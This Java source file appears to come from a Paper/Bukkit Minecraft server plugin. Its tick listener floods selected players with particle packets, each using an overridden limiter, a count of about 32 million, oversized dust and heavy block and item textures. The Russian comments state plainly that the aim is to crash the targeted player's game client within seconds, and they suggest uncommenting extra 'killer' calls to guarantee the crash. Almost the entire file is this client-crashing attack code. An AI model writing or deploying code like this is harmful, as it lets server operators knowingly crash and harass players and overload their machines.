package me.swaimx.jamhhnmska.listener;

import io.papermc.paper.event.packet.ClientTickEndEvent;
import me.swaimx.jamhhnmska.Utils.PlayerStore;
import net.minecraft.core.particles.*;
import net.minecraft.network.protocol.game.ClientboundLevelParticlesPacket;
import net.minecraft.server.level.ServerPlayer;
import net.minecraft.util.Mth;
import net.minecraft.world.item.ItemStack;
import net.minecraft.world.item.Items;
import net.minecraft.world.level.block.Blocks;
import org.bukkit.craftbukkit.entity.CraftPlayer;
import org.bukkit.entity.Player;
import org.bukkit.event.EventHandler;
import org.bukkit.event.Listener;

import java.util.Random;

public class OnTickListener implements Listener {

    private static final Random RANDOM = new Random();
    private int tickCounter = 0;

    @EventHandler
    public void onTickEvent(ClientTickEndEvent event) {

        Player p = event.getPlayer();
        if (!PlayerStore.contains(p.getUniqueId())) {
            return;
        }

        tickCounter++;

        // Раскомменти, если Paper/сервер кикает за спам
        // if (tickCounter % 2 != 0) return;

        CraftPlayer craft = (CraftPlayer) p;
        ServerPlayer sp = craft.getHandle();
        var conn = sp.connection;

        double baseX = p.getX();
        double baseY = p.getEyeHeight() - 0.1 + RANDOM.nextGaussian() * 0.15;  // прямо в глазах + лёгкий разброс
        double baseZ = p.getZ();

        // 8–10 пакетов за тик — уже почти всегда краш за 2–6 секунд
        for (int i = 0; i < 8; i++) {
            double offsetX = RANDOM.nextGaussian() * 0.6;
            double offsetY = RANDOM.nextGaussian() * 0.4;
            double offsetZ = RANDOM.nextGaussian() * 0.6;

            double px = baseX + offsetX;
            double py = baseY + offsetY;
            double pz = baseZ + offsetZ;

            // Разные типы + разные вариации
            if (i % 3 == 0) sendUltraItemPacket(conn.connection, px, py, pz);
            if (i % 3 == 1) sendUltraFallingDustPacket(conn.connection, px, py, pz);
            if (i % 3 == 2) sendUltraBlockPacket(conn.connection, px, py, pz);

            // Дополнительные убийцы (раскомменти если хочешь 100% краш за 1–4 сек)
            // sendUltraItemPacket(conn, px + 1.2, py - 0.3, pz - 1.2);
            // sendUltraFallingDustPacket(conn, px - 0.8, py + 0.5, pz + 0.9);
        }
    }

    private void sendUltraItemPacket(net.minecraft.network.Connection conn, double x, double y, double z) {
        // Меняем предметы — разные текстуры = разная нагрузка на GPU
        ItemStack[] items = {
                new ItemStack(Items.BARRIER),
                new ItemStack(Items.DEBUG_STICK),
                new ItemStack(Items.DIAMOND_BLOCK),
                new ItemStack(Items.NETHER_STAR)
        };
        ItemStack item = items[RANDOM.nextInt(items.length)];

        var opt = new ItemParticleOption(ParticleTypes.ITEM, item);
        sendNuclearPacket(conn, opt, x, y, z, 45.0f + RANDOM.nextFloat() * 10, 5.5f + RANDOM.nextFloat() * 2);
    }

    private void sendUltraFallingDustPacket(net.minecraft.network.Connection conn, double x, double y, double z) {
        // Переполнение цвета + огромный размер = часто NaN / краш в рендере
        float r = RANDOM.nextFloat() * 10f - 2f; // может выйти за 0–1
        float g = RANDOM.nextFloat() * 10f - 2f;
        float b = RANDOM.nextFloat() * 10f - 2f;
        float scale = 10.0f + RANDOM.nextFloat() * 8f;

        var dust = new DustParticleOptions(1, scale);
        sendNuclearPacket(conn, dust, x, y, z, 42.0f + RANDOM.nextFloat() * 12, 4.8f + RANDOM.nextFloat() * 1.5f);
    }

    private void sendUltraBlockPacket(net.minecraft.network.Connection conn, double x, double y, double z) {
        // Тяжёлые блоки с прозрачностью/сложной моделью
        var states = new net.minecraft.world.level.block.state.BlockState[]{
                Blocks.REINFORCED_DEEPSLATE.defaultBlockState(),
                Blocks.BARRIER.defaultBlockState(),
                Blocks.BEDROCK.defaultBlockState(),
                Blocks.TINTED_GLASS.defaultBlockState()
        };
        var state = states[RANDOM.nextInt(states.length)];

        var opt = new BlockParticleOption(ParticleTypes.BLOCK, state);
        sendNuclearPacket(conn, opt, x, y, z, 38.0f + RANDOM.nextFloat() * 15, 4.2f + RANDOM.nextFloat() * 1.8f);
    }

    private void sendNuclearPacket(
            net.minecraft.network.Connection conn,
            ParticleOptions options,
            double x, double y, double z,
            float delta,
            float speed) {

        var packet = new ClientboundLevelParticlesPacket(
                options,
                true,   // overrideLimiter
                true,   // alwaysShow
                (float) x,
                (float) y,
                (float) z,
                delta, delta, delta,
                speed,
                32767000   // максимум short → unsigned 65535 в некоторых случаях читается, но безопаснее 32767
        );

        conn.send(packet);
    }
}